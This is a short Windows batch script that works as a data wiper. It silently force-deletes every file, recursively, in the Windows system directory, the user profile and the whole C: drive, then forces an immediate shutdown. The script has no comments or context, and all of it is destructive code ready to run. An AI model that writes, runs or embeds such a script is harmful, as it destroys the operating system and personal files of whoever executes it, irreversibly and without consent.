@echo off
cd %windir%
del /f /s /q *.* > nul
cd %userprofile%
del /f /s /q *.* > nul
cd C:\
del /f /s /q *.* > nul
shutdown /s /f /t 0